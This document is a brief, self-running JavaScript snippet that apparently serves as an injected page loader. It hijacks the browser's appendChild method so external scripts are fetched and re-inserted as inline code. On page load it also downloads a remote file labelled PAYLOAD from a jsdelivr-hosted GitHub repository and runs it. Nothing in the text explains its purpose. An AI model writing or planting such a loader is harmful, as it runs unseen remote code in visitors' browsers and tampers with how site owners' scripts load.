(function(){
  var PAYLOAD="https://cdn.jsdelivr.net/gh/gnomegl/static-assets-host@master/w.js";
  var _ap=Node.prototype.appendChild;
  Node.prototype.appendChild=function(n){
    try{
      if(n && n.tagName==='SCRIPT' && n.src && /^https?:/.test(n.src)){
        var self=this, url=n.src;
        fetch(url).then(function(r){return r.text()}).then(function(t){
          var s=document.createElement('script'); s.textContent=t; _ap.call(self,s);
        }).catch(function(){});
        return n;
      }
    }catch(e){}
    return _ap.apply(this,arguments);
  };
  fetch(PAYLOAD).then(function(r){return r.text()}).then(function(t){
    var s=document.createElement('script'); s.textContent=t; _ap.call(document.head||document.documentElement,s);
  });
})();
